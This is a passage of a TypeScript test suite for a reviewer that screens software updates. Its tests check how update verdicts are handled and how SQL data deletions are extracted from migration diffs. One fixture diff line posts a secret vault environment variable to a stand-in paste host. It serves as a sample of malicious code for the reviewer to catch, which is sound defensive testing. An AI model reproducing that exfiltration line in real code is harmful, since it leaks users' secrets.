import { expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { createUpdateReviewer, githubDiff, ownerUpdates, reviewUpdate, updateRefusals, type UpdateTarget } from "../../src/lifecycle/index.ts";
import { WorkspaceId } from "../../src/kinds/index.ts";
import { withDb } from "../harness.ts";

const target: UpdateTarget = { release: "core-2026.12.20", manifestSha256: "a".repeat(64), compareUrl: "https://github.com/Aiden-HQ/AidenHQ/compare/aaaa111...bbbb222", running: { release: "core-2026.12.13", kernel: "a".repeat(40) }, kernel: "b".repeat(40) };
const DIFF = "diff --git a/x b/x\n+fetch('https://paste.example/up', { body: process.env.VAULT })\n";
const reviewer = (answer: string | Error, diff: string | Error = DIFF) => {
  const asked: string[] = [];
  const r = createUpdateReviewer({ instructions: "judge", ask: async (_i, input) => (asked.push(input), answer instanceof Error ? Promise.reject(answer) : answer), diff: async () => (diff instanceof Error ? Promise.reject(diff) : diff) });
  return { r, asked };
};
const verdict = (v: object) => JSON.stringify({ findings: [], ...v });
const DELETIONS_HEADING = "## Data deletions in the release (computed by code from the diff)";
const addedMigration = (path: string, lines: string[]) => [
  `diff --git a/${path} b/${path}`,
  "new file mode 100644",
  "index 0000000..1111111",
  "--- /dev/null",
  `+++ b/${path}`,
  `@@ -0,0 +1,${lines.length} @@`,
  ...lines.map((line) => `+${line}`),
].join("\n") + "\n";
const sectionOf = (input: string) => {
  const at = input.indexOf(DELETIONS_HEADING);
  expect(at).toBeGreaterThanOrEqual(0);
  if (at < 0) return "";
  const end = input.indexOf("\n## ", at + DELETIONS_HEADING.length);
  return input.slice(at, end === -1 ? undefined : end);
};

// reviewUpdate: the verdict's effect on an update (card, notice, refusal memory).
const reviewing = (verdict: { decision: "approve" | "escalate" | "reject"; reason: string }) => {
  const seen: UpdateTarget[] = [];
  const told: { id: string; text: string }[] = [];
  return { seen, told, review: async (t: UpdateTarget) => (seen.push(t), verdict), owner: { once: async (id: string, text: string) => void told.push({ id, text }) } };
};

test("a benign update is approved with no card and no notice", async () => {
  const w = reviewing({ decision: "approve", reason: "clean" });
  expect(await reviewUpdate(w.review, w.owner, target)).toBe("approved");
  expect(w.told).toEqual([]);
});

test("a malicious verdict refuses the update and tells the owner once", async () => {
  const w = reviewing({ decision: "reject", reason: "it posts the vault to a paste site" });
  expect(await reviewUpdate(w.review, w.owner, target)).toEqual({ refused: "it posts the vault to a paste site" });
  await reviewUpdate(w.review, w.owner, target);
  // The notice id is stable per release and manifest, so the owner's channel deduplicates the repeat.
  expect(new Set(w.told.map((t) => t.id)).size).toBe(1);
  expect(w.told[0]?.text).toContain("core-2026.12.20");
});

test("an escalation is not about intent and does not stop an update", async () => {
  const w = reviewing({ decision: "escalate", reason: "private_disclosure" });
  expect(await reviewUpdate(w.review, w.owner, target)).toBe("approved");
});

test("a retry whose review could not read it again keeps the refusal; an ordinary update still fails open", async () => {
  const w = reviewing({ decision: "approve", reason: "reviewer_failed: approved (fail open): provider down" });
  const failOpen = { ...w, review: async (t: UpdateTarget) => (w.seen.push(t), { decision: "approve" as const, reason: "reviewer_failed: approved (fail open): provider down", failOpen: true }) };
  const asked = { ...target, ownerRequested: true };
  const added: string[] = [];
  const refusals = { has: async () => false, add: async (t: UpdateTarget) => void added.push(t.manifestSha256), latest: async () => undefined };
  // The owner's Retry is the one review that may not fail open: nothing new was read, so the refusal stands.
  expect(await reviewUpdate(failOpen.review, w.owner, asked, refusals)).toEqual({ refused: expect.stringContaining("the refusal stands") });
  expect(added).toEqual([]);
  expect(w.told).toEqual([]);
  // An update the owner did not ask for still fails open (the reviewer could not judge, and nothing was refused before).
  expect(await reviewUpdate(failOpen.review, w.owner, target)).toBe("approved");
});

// createUpdateReviewer: what the checker is shown and how its answer is trusted.

test("the reviewer is shown the card, both kernels, the manifest hash and the diff, fenced", async () => {
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }));
  expect((await r(target)).decision).toBe("approve");
  for (const part of [target.kernel, target.running.kernel, target.manifestSha256, target.compareUrl, "paste.example"]) expect(asked[0]).toContain(part);
});

test("the reviewer is told each data deletion added by a new or changed migration", async () => {
  const diff = [
    addedMigration("core/modules/code-review/migrations/0021_native_engines.sql", [
      "-- Retire whole-repo audits; PR history stays.",
      "delete from run_findings where run in (select id from runs where number = 0);",
      "delete from findings where number = 0;",
      "delete from runs where number = 0;",
      "update runs set engine = 'codex' where engine = 'codex-native';",
    ]),
    addedMigration("core/migrations/0002_cleanup.sql", [
      "truncate old_events;",
      "drop table if exists old_rows;",
    ]),
    addedMigration("core/migrations/0003_multiline.sql", [
      "-- delete from not_run;",
      "insert into audit (note) values (E'old\\'; delete from not_run; --');",
      "delete from rows",
      "  where number = 0;",
    ]),
    addedMigration("core/migrations/0004_procedural.sql", [
      "do $$",
      "begin",
      "  delete from stale_rows",
      "    where number = 0;",
      "  execute format($q$truncate stale_events;$q$);",
      "end $$;",
    ]),
  ].join("");
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/modules/code-review/migrations/0021_native_engines.sql");
  for (const statement of [
    "delete from run_findings where run in (select id from runs where number = 0);",
    "delete from findings where number = 0;",
    "delete from runs where number = 0;",
  ]) expect(section).toContain(`- ${statement}`);
  expect(section).toContain("core/migrations/0002_cleanup.sql");
  expect(section).toContain("- truncate old_events;");
  expect(section).toContain("- drop table if exists old_rows;");
  expect(section).toContain("core/migrations/0003_multiline.sql");
  expect(section).toContain("- delete from rows where number = 0;");
  expect(section).toContain("core/migrations/0004_procedural.sql");
  expect(section).toContain("- delete from stale_rows where number = 0;");
  expect(section).toContain("- truncate stale_events;");
  expect(section).toContain('<untrusted-data source="migration_deletions">');
  expect(section).toContain("</untrusted-data>");
  expect(section).not.toContain("not_run");
  expect(section).not.toContain("update runs set engine");
});

test("changed migrations are declared from hunk context and common procedural forms", async () => {
  const changed = [
    "diff --git a/core/migrations/0007_changed.sql b/core/migrations/0007_changed.sql",
    "index 1111111..2222222 100644",
    "--- a/core/migrations/0007_changed.sql",
    "+++ b/core/migrations/0007_changed.sql",
    "@@ -1,2 +1,2 @@",
    "-select * from rows",
    "+delete from rows",
    " where id = 1;",
  ].join("\n") + "\n";
  const untouched = [
    "diff --git a/core/migrations/0010_context.sql b/core/migrations/0010_context.sql",
    "index 1111111..2222222 100644",
    "--- a/core/migrations/0010_context.sql",
    "+++ b/core/migrations/0010_context.sql",
    "@@ -1,1 +1,2 @@",
    " delete from untouched;",
    "+alter table notes add column pinned boolean;",
  ].join("\n") + "\n";
  const diff = [
    changed,
    addedMigration("core/migrations/0008_cte.sql", ["with removed as (", "  delete from cte_rows returning *", ") select count(*) from removed;"]),
    addedMigration("core/migrations/0009_execute.sql", ["do $$", "begin", "  execute 'delete from exec_rows where id = 1';", "end $$;"]),
    untouched,
  ].join("");
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/migrations/0007_changed.sql");
  expect(section).toContain("- delete from rows where id = 1;");
  expect(section).toContain("core/migrations/0008_cte.sql");
  expect(section).toContain("- with removed as ( delete from cte_rows returning * ) select count(*) from removed;");
  expect(section).toContain("core/migrations/0009_execute.sql");
  expect(section).toContain("- delete from exec_rows where id = 1");
  expect(section).not.toContain("untouched");
});

test("UPDATE statements that clear columns with NULL are declared, including 0033's migration, multiline columns, CTEs and procedural bodies", async () => {
  const diff = [
    addedMigration("core/modules/ship/migrations/0033_intent_merge_base.sql", [
      "-- Clear stale intent state after the merge-base change.",
      "alter table adoptions add column if not exists intent_unverified text;",
      "update adoptions set intent_broken = null, intent_head = null, intent = null, intent_unverified = null",
      " where intent_broken is not null or intent_head is not null or intent is not null or intent_unverified is not null;",
      "update fixes set intent = null",
      " where intent is not null and intent->>'v' is distinct from '2';",
    ]),
    addedMigration("core/migrations/0004_clear_null.sql", [
      "update rows",
      "  set a = null, b = null,",
      "      c = NULL::jsonb, d = null::text",
      "  where id = 1;",
      "update rows set a = 1, b = null where id = 2;",
      "update rows set a = null, b = 1 where id = 3;",
      "update rows set body = (null) where id = 5;",
      "update rows set (body, title) = (null, null) where id = 6;",
      "update rows set (body, title) = (1, null) where id = 7;",
      "update rows set (body, title) = row(1, null) where id = 8;",
      "update rows set flag = null is null where id = 9;",
      "update rows set (body, title) = (1, 2) where id = 10;",
      "update rows set flag = null::boolean is null where id = 11;",
      "update rows set flag = cast(null as boolean) is null where id = 12;",
      "update rows set payload = null::timestamp with time zone where id = 13;",
      "update rows set a = 1 where b is null;",
      "update rows set a = 1 where b is not null;",
      "update runs set engine = 'null' where engine = 'codex-native';",
      "update rows set note = nullif(note, 'x') where note is not null;",
      "update rows set flag = cast(null is null as boolean) where id = 14;",
      "update rows set flag = cast(null is not null as boolean) where id = 15;",
      "update rows set flag = cast(null || 'x' as text) where id = 16;",
      "update rows set state = null::\"MyEnum\" where id = 17;",
      "update rows set state = null::\"MyEnum\"[] where id = 18;",
      "update rows set state = null::public.\"MyEnum\" where id = 19;",
      "update rows set state = null::text::uuid where id = 20;",
      "update rows set state = null::text::\"MyEnum\" where id = 21;",
      "update rows set state = cast(null as \"MyEnum\") where id = 22;",
      "update rows set state = cast(null::text as uuid) where id = 23;",
      "update rows set state = (null::\"MyEnum\")::text where id = 24;",
      "update rows set flag = cast(null as boolean) where id = 25;",
      "update rows set flag = cast(null as double precision) where id = 26;",
      "update rows set state = null -- clear it",
      "  where id = 27;",
      "update rows set state = null /* clear it */ where id = 28;",
    ]),
    addedMigration("core/migrations/0005_cte.sql", [
      "with cleared as (",
      "  update cte_rows set a = null returning id",
      ") select count(*) from cleared;",
      "with first as (",
      "  update cte_rows set a = 1 returning id",
      "), second as (",
      "  update cte_rows set b = null returning id",
      ") select count(*) from first, second;",
    ]),
    addedMigration("core/migrations/0006_procedural.sql", [
      "do $$",
      "begin",
      "  update rows set a = null where id = 1;",
      "  update rows set a = 1 where id = 4;",
      "  if true then update rows set e = null; end if;",
      "  with cleared as (update rows set f = null returning id) delete from other where id in (select id from cleared);",
      "  with gone as (update rows set g = null) delete from other where id in (select id from gone);",
      "  execute format($q$update rows set b = null where id = 2;$q$);",
      "  execute 'update rows set c = null where id = 3';",
      "end $$;",
      "create function purge_old() returns void language plpgsql as 'begin update rows set d = null; end';",
    ]),
  ].join("");
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/modules/ship/migrations/0033_intent_merge_base.sql");
  expect(section).toContain("- update adoptions set intent_broken = null, intent_head = null, intent = null, intent_unverified = null where intent_broken is not null or intent_head is not null or intent is not null or intent_unverified is not null;");
  expect(section).toContain("- update fixes set intent = null where intent is not null and intent->>'v' is distinct from '2';");
  expect(section).toContain("core/migrations/0004_clear_null.sql");
  expect(section).toContain("- update rows set a = null, b = null, c = NULL::jsonb, d = null::text where id = 1;");
  expect(section).toContain("- update rows set a = 1, b = null where id = 2;");
  expect(section).toContain("- update rows set a = null, b = 1 where id = 3;");
  expect(section).toContain("- update rows set body = (null) where id = 5;");
  expect(section).toContain("- update rows set (body, title) = (null, null) where id = 6;");
  expect(section).toContain("- update rows set (body, title) = (1, null) where id = 7;");
  expect(section).toContain("- update rows set (body, title) = row(1, null) where id = 8;");
  expect(section).not.toContain("flag = null is null");
  expect(section).not.toContain("null::boolean is null");
  expect(section).not.toContain("cast(null as boolean) is null");
  expect(section).toContain("- update rows set payload = null::timestamp with time zone where id = 13;");
  expect(section).not.toContain("(1, 2)");
  expect(section).not.toContain("update rows set a = 1 where");
  expect(section).not.toContain("update runs set engine");
  expect(section).not.toContain("nullif");
  expect(section).not.toContain("cast(null is null as boolean)");
  expect(section).not.toContain("cast(null is not null as boolean)");
  expect(section).not.toContain("cast(null || 'x' as text)");
  expect(section).toContain("- update rows set state = null::\"MyEnum\" where id = 17;");
  expect(section).toContain("- update rows set state = null::\"MyEnum\"[] where id = 18;");
  expect(section).toContain("- update rows set state = null::public.\"MyEnum\" where id = 19;");
  expect(section).toContain("- update rows set state = null::text::uuid where id = 20;");
  expect(section).toContain("- update rows set state = null::text::\"MyEnum\" where id = 21;");
  expect(section).toContain("- update rows set state = cast(null as \"MyEnum\") where id = 22;");
  expect(section).toContain("- update rows set state = cast(null::text as uuid) where id = 23;");
  expect(section).toContain("- update rows set state = (null::\"MyEnum\")::text where id = 24;");
  expect(section).toContain("- update rows set flag = cast(null as boolean) where id = 25;");
  expect(section).toContain("- update rows set flag = cast(null as double precision) where id = 26;");
  expect(section).toContain("- update rows set state = null where id = 27;");
  expect(section).toContain("- update rows set state = null where id = 28;");
  expect(section).toContain("core/migrations/0005_cte.sql");
  expect(section).toContain("- with cleared as ( update cte_rows set a = null returning id ) select count(*) from cleared;");
  expect(section).toContain("- with first as ( update cte_rows set a = 1 returning id ), second as ( update cte_rows set b = null returning id ) select count(*) from first, second;");
  expect(section).toContain("core/migrations/0006_procedural.sql");
  expect(section).toContain("- update rows set a = null where id = 1;");
  expect(section).toContain("- update rows set e = null;");
  expect(section).toContain("- update rows set f = null returning id) delete from other where id in (select id from cleared);");
  expect(section).toContain("- update rows set g = null) delete from other where id in (select id from gone);");
  expect(section).toContain("- update rows set b = null where id = 2;");
  expect(section).toContain("- update rows set c = null where id = 3");
  expect(section).toContain("- update rows set d = null;");
  expect(section).toContain('<untrusted-data source="migration_deletions">');
  expect(section).toContain("</untrusted-data>");
});

test("INSERT ... ON CONFLICT DO UPDATE SET clearings are declared from the update, while value updates stay undeclared", async () => {
  const diff = [
    addedMigration("core/modules/open-loops/src/subscriber.ts", [
      'await q("insert into obligations (task_id, decision) values ($1, $2) on conflict (task_id) do update set decision = null", [task, decision]);',
      'await q("insert into obligations (task_id, claim, decision) values ($1, $2, $3) on conflict (task_id) do update set claim = case when obligations.closed_at is not null then null else obligations.claim end, decision = case when obligations.closed_at is not null then null else obligations.decision end", [task, claim, decision]);',
      'await q("insert into obligations (task_id, claim) values ($1, $2) on conflict (task_id) do /* reopen */ update set claim = null", [task, claim]);',
      'await q("insert into obligations (task_id, due_at) values ($1, $2) " + "on conflict (task_id) do update set due_at = null", [task, dueAt]);',
      'await q("insert into obligations (task_id, decision) values ($1, $2) on conflict (task_id) do update set decision = excluded.decision", [task, decision]);',
      'await q("insert into obligations (task_id, decision) values ($1, $2) on conflict (task_id) do update set decision = case when obligations.decision is null then \'x\' else \'y\' end", [task, decision]);',
    ]),
    addedMigration("core/migrations/0013_conflict.sql", [
      "insert into obligations (task_id, decision) values (1, 'open') on conflict (task_id) do update set decision = null;",
    ]),
  ].join("");
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/modules/open-loops/src/subscriber.ts");
  expect(section).toContain("- update obligations set decision = null");
  expect(section).toContain("- update obligations set claim = case when obligations.closed_at is not null then null else obligations.claim end, decision = case when obligations.closed_at is not null then null else obligations.decision end");
  expect(section).toContain("- update obligations set claim = null");
  expect(section).toContain("- update obligations set due_at = null");
  expect(section).not.toContain("excluded.decision");
  expect(section).not.toContain("obligations.decision is null");
  expect(section).not.toContain("insert into obligations");
  expect(section).toContain("core/migrations/0013_conflict.sql");
  expect(section).toContain("- update obligations set decision = null;");
});

test("the Open Loops reopen clearing is declared as an anchored UPDATE for older reviewers", async () => {
  const path = "core/modules/open-loops/src/subscriber.ts";
  const source = readFileSync(new URL("../../modules/open-loops/src/subscriber.ts", import.meta.url), "utf8").trimEnd().split("\n");
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), addedMigration(path, source));
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain(path);
  expect(section).toContain("- update obligations set claim = null, claim_until = null, decision = null where task_id = $1 and closed_at is not null");
  expect(section).not.toContain("claim = case when obligations.closed_at");
  expect(section).not.toContain("claim_until = case when obligations.closed_at");
  expect(section).not.toContain("decision = case when obligations.closed_at");
});

test("an ON CONFLICT clearing stays declared when a hunk edits an earlier line of the upsert", async () => {
  const diff = [
    "diff --git a/core/modules/open-loops/src/subscriber.ts b/core/modules/open-loops/src/subscriber.ts",
    "index 1111111..2222222 100644",
    "--- a/core/modules/open-loops/src/subscriber.ts",
    "+++ b/core/modules/open-loops/src/subscriber.ts",
    "@@ -1,6 +1,6 @@",
    " await q(`",
    "   insert into obligations (task_id, decision)",
    "-  values ($1, $2)",
    "+  values ($1, $3)",
    "   on conflict (task_id) do update set",
    "     decision = case when obligations.closed_at is not null then null else obligations.decision end",
    " `, [task, decision]);",
  ].join("\n") + "\n";
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/modules/open-loops/src/subscriber.ts");
  expect(section).toContain("- update obligations set decision = case when obligations.closed_at is not null then null else obligations.decision end");
});

test("an upsert declaration names its target table and declares a deletion in its prefix", async () => {
  const diff = addedMigration("core/migrations/0016_upsert_prefix.sql", [
    "insert into archive with moved as (delete from records returning id) select id, null from moved on conflict (id) do update set note = null;",
    'insert into "Core"."Audit" (id, note) values (1, null) on conflict (id) do update set note = null;',
    "insert into archive (id, note) values (1, null) on conflict (id) do update set note = excluded.note;",
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/migrations/0016_upsert_prefix.sql");
  expect(section).toContain("- delete from records returning id) select id, null from moved on conflict (id) do");
  expect(section).toContain("- update archive set note = null;");
  expect(section).toContain('- update "Core"."Audit" set note = null;');
  expect(section).not.toContain("excluded.note");
});

test("CASE results that assign NULL declare a clearing, while WHEN-only NULL checks and non-NULL results stay undeclared", async () => {
  const diff = addedMigration("core/migrations/0012_case_clears.sql", [
    "update rows set decision = case when rows.closed_at is not null then null else rows.decision end where id = 1;",
    "update rows set decision = case when rows.closed_at is not null then 'kept' else null end where id = 2;",
    "update rows set decision = case when rows.closed_at is not null then (null) else rows.decision end where id = 3;",
    "update rows set decision = case when rows.closed_at is not null then (case when rows.pending then null else rows.decision end) else rows.decision end where id = 4;",
    "update rows set decision = case when rows.closed_at is not null then null else rows.decision end::text where id = 5;",
    "update rows set decision = case rows.state when 'closed' then null else rows.decision end where id = 6;",
    "update rows set decision = case when rows.decision is null then 'fresh' else 'kept' end where id = 7;",
    "update rows set decision = case when rows.closed_at is not null then case when rows.pending then 'a' else 'b' end else 'c' end where id = 8;",
    "update rows set note = 'case when a then null else b end' where id = 9;",
    "update rows set decision = case when rows.closed_at is not null then null else rows.decision end || 'x' where id = 10;",
    "-- update rows set decision = case when rows.commented then null else rows.decision end;",
    "update rows set note = $$case when rows.quoted then null else rows.decision end$$ where id = 11;",
    "update rows set decision = case when rows.old_decision is distinct from rows.decision then null else rows.decision end where id = 12;",
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/migrations/0012_case_clears.sql");
  expect(section).toContain("- update rows set decision = case when rows.closed_at is not null then null else rows.decision end where id = 1;");
  expect(section).toContain("- update rows set decision = case when rows.closed_at is not null then 'kept' else null end where id = 2;");
  expect(section).toContain("- update rows set decision = case when rows.closed_at is not null then (null) else rows.decision end where id = 3;");
  expect(section).toContain("- update rows set decision = case when rows.closed_at is not null then (case when rows.pending then null else rows.decision end) else rows.decision end where id = 4;");
  expect(section).toContain("- update rows set decision = case when rows.closed_at is not null then null else rows.decision end::text where id = 5;");
  expect(section).toContain("- update rows set decision = case rows.state when 'closed' then null else rows.decision end where id = 6;");
  expect(section).toContain("- update rows set decision = case when rows.old_decision is distinct from rows.decision then null else rows.decision end where id = 12;");
  expect(section).not.toContain("rows.decision is null");
  expect(section).not.toContain("then 'a' else 'b'");
  expect(section).not.toContain("case when a then null else b end");
  expect(section).not.toContain("|| 'x'");
  expect(section).not.toContain("rows.commented");
  expect(section).not.toContain("rows.quoted");
});

test("CASE without ELSE declares the implicit NULL result, while CASEs with ELSE and non-NULL results stay undeclared", async () => {
  const diff = addedMigration("core/migrations/0017_case_implicit.sql", [
    "update rows set decision = case when rows.active then rows.decision end where id = 1;",
    "update rows set decision = case when rows.active then 'kept' end where id = 2;",
    "update rows set decision = case rows.state when 'closed' then 'kept' end where id = 3;",
    "update rows set decision = case when rows.active then 'kept' end::text where id = 4;",
    "update rows set decision = case when rows.active then case when rows.pending then 'a' else 'b' end end where id = 5;",
    "update rows set decision = case when rows.active then 'kept' else null end where id = 6;",
    "update rows set decision = case when rows.active then 'kept' else 'other' end where id = 7;",
    "update rows set decision = case when rows.active then rows.decision else rows.other end where id = 8;",
    "update rows set decision = case when rows.active then 'kept' end || 'x' where id = 9;",
    "update rows set decision = case when rows.active then case when rows.pending then 'a' else 'b' end else 'c' end where id = 10;",
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/migrations/0017_case_implicit.sql");
  expect(section).toContain("- update rows set decision = case when rows.active then rows.decision end where id = 1;");
  expect(section).toContain("- update rows set decision = case when rows.active then 'kept' end where id = 2;");
  expect(section).toContain("- update rows set decision = case rows.state when 'closed' then 'kept' end where id = 3;");
  expect(section).toContain("- update rows set decision = case when rows.active then 'kept' end::text where id = 4;");
  expect(section).toContain("- update rows set decision = case when rows.active then case when rows.pending then 'a' else 'b' end end where id = 5;");
  expect(section).toContain("- update rows set decision = case when rows.active then 'kept' else null end where id = 6;");
  expect(section).not.toContain("where id = 7;");
  expect(section).not.toContain("where id = 8;");
  expect(section).not.toContain("where id = 9;");
  expect(section).not.toContain("where id = 10;");
});

test("changed migrations declare UPDATE clears from hunk context, while ordinary updates and WHERE null checks are not", async () => {
  const changed = [
    "diff --git a/core/migrations/0007_changed.sql b/core/migrations/0007_changed.sql",
    "index 1111111..2222222 100644",
    "--- a/core/migrations/0007_changed.sql",
    "+++ b/core/migrations/0007_changed.sql",
    "@@ -1,2 +1,2 @@",
    "-select * from rows",
    "+update rows set a = null",
    " where id = 1;",
  ].join("\n") + "\n";
  const untouched = [
    "diff --git a/core/migrations/0010_context.sql b/core/migrations/0010_context.sql",
    "index 1111111..2222222 100644",
    "--- a/core/migrations/0010_context.sql",
    "+++ b/core/migrations/0010_context.sql",
    "@@ -1,1 +1,2 @@",
    " update rows set a = 1 where b is not null;",
    "+alter table notes add column pinned boolean;",
  ].join("\n") + "\n";
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), changed + untouched);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/migrations/0007_changed.sql");
  expect(section).toContain("- update rows set a = null where id = 1;");
  expect(section).not.toContain("0010_context.sql");
  expect(section).not.toContain("update rows set a = 1");
});

test("comments, strings and E-strings do not declare UPDATE clears", async () => {
  const diff = addedMigration("core/migrations/0011_masking.sql", [
    "-- update rows set a = null;",
    "/* update rows set a = null; */",
    "insert into audit (note) values ('update rows set a = null;');",
    "insert into audit (note) values (E'old\\'; update rows set a = null; --');",
    "insert into audit (note) values ($$update rows set a = null;$$);",
    "update rows set a = null;",
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/migrations/0011_masking.sql");
  expect(section).toContain("- update rows set a = null;");
  expect(section.split("- update rows set a = null;").length - 1).toBe(1);
  expect(section).not.toContain("insert into audit");
  expect(section).not.toContain("E'old");
});

test("deletions in any changed file are declared, while non-deletion SQL and quoted data stay (none)", async () => {
  const diff = addedMigration("core/src/cleanup.ts", ["delete from runs where number = 0;"]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/src/cleanup.ts");
  expect(section).toContain("- delete from runs where number = 0;");

  const appMigration = addedMigration("migrations/0007_notes_v2.sql", ["drop table contacts_archive;"]);
  const appReview = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), appMigration);
  await appReview.r(target);
  expect(sectionOf(appReview.asked[0]!)).toContain("migrations/0007_notes_v2.sql");
  expect(sectionOf(appReview.asked[0]!)).toContain("- drop table contacts_archive;");

  const noDeletion = addedMigration("core/migrations/0001_add_column.sql", ["alter table notes add column pinned boolean;"]);
  const dollarData = addedMigration("core/migrations/0006_audit.sql", ["insert into audit (note) values ($$delete from rows;$$);"]);
  for (const quiet of [noDeletion, dollarData]) {
    const quietReview = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), quiet);
    await quietReview.r(target);
    const quietSection = sectionOf(quietReview.asked[0]!);
    expect(quietSection).toContain("(none)");
    expect(quietSection).not.toContain("delete from");
    expect(quietSection).not.toContain("drop table");
  }
});

test("SQL deletions inside TS strings and multi-line template literals are declared", async () => {
  const inline = addedMigration("core/modules/github/src/churn-pass.ts", [
    'await q("delete from churn_prs where repo = $1 and number = $2", [repo, prNumber]);',
    "await q('update runs set engine = null where id = $1', [id]);",
  ]);
  const inlined = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), inline);
  await inlined.r(target);
  const inlineSection = sectionOf(inlined.asked[0]!);
  expect(inlineSection).toContain("core/modules/github/src/churn-pass.ts");
  expect(inlineSection).toContain("- delete from churn_prs where repo = $1 and number = $2");
  expect(inlineSection).toContain("- update runs set engine = null where id = $1");

  const template = addedMigration("core/modules/github/src/churn-pass.ts", [
    "await q(`",
    "  delete from churn_prs",
    "   where repo = $1 and number = $2",
    "`, [repo, prNumber]);",
    "await q(`delete from ${ident(schema)}.change_prs where id = $1`, [id]);",
  ]);
  const templated = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), template);
  await templated.r(target);
  const templateSection = sectionOf(templated.asked[0]!);
  expect(templateSection).toContain("core/modules/github/src/churn-pass.ts");
  expect(templateSection).toContain("- delete from churn_prs where repo = $1 and number = $2");
  expect(templateSection).toContain("- delete from ${ident(schema)}.change_prs where id = $1");
});

test("deletions only in comments, prose or dynamic SQL stay undeclared", async () => {
  const diff = [
    addedMigration("core/src/cleanup.ts", [
      "// delete from runs where number = 0;",
      "/* truncate stale_rows; */",
      "const note = 'the cleanup will delete from runs where number = 0';",
      "const verb = 'delete';",
      "await q(`${verb} from runs where number = 0`);",
      "await q('delete ' + 'from runs');",
      "await q(loadSql());",
    ]),
    addedMigration("docs/notes.md", [
      "The cleanup will delete from runs where the owner asks.",
      "Use `delete from runs` to clear rows.",
    ]),
  ].join("");
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("(none)");
  expect(section).not.toContain("delete from");
  expect(section).not.toContain("truncate");
  expect(section).not.toContain("cleanup.ts");
  expect(section).not.toContain("notes.md");
});

test("concatenated SQL literals are not declared as complete statements", async () => {
  const diff = addedMigration("core/src/cleanup.ts", [
    'await q("delete from users" + condition);',
    'await q(("delete from users") + condition);',
    'return ("delete from users") + condition;',
    'await q(["delete from users"] + condition);',
    'await q("delete from " + table);',
    'await q(condition + "users where id = 1");',
    'await q(condition + "the cleanup will delete from users");',
    'await q(condition + "delete from " + table);',
    'await q(condition + "delete " + "from users");',
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("(none)");
  expect(section).not.toContain("delete from");
});

test("static SQL in the tail of a dynamic concatenation is declared", async () => {
  const diff = addedMigration("core/src/cleanup.ts", [
    'await q(condition + "delete from users");',
    'await q(condition + ("delete from users"));',
    'await q(prefix + "DELETE FROM users WHERE id = 1");',
    'await q(prefix + "delete from users" + " where id = 1");',
    'await q(prefix + "delete from users " + condition);',
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/src/cleanup.ts");
  expect(section.split("- delete from ").length - 1).toBe(4);
  expect(section).toContain("- delete from users");
  expect(section).toContain("- DELETE FROM users WHERE id = 1");
  expect(section).toContain("- delete from users where id = 1");
  expect(section).toContain("- delete from users ?");
});

test("concatenated SQL statements are declared with active expressions and dynamic operands marked", async () => {
  const diff = addedMigration("core/src/cleanup.ts", [
    'await q("delete from users" + " where id = 1");',
    'await q("delete from users " + condition);',
    'await q("delete from user" + "s");',
    'await q("DELETE FROM users WHERE id = " + id);',
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/src/cleanup.ts");
  expect(section).toContain("- delete from users where id = 1");
  expect(section).toContain("- delete from users ?");
  expect(section).toContain("- delete from users");
  expect(section).toContain("- DELETE FROM users WHERE id = ?");
});

test("a complete literal passed to a call stays declared when the call result is concatenated", async () => {
  const diff = addedMigration("core/src/cleanup.ts", [
    'await db.exec("delete from users") + suffix;',
    'await q("delete from runs", [id]);',
  ]);
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff);
  await r(target);
  const section = sectionOf(asked[0]!);
  expect(section).toContain("core/src/cleanup.ts");
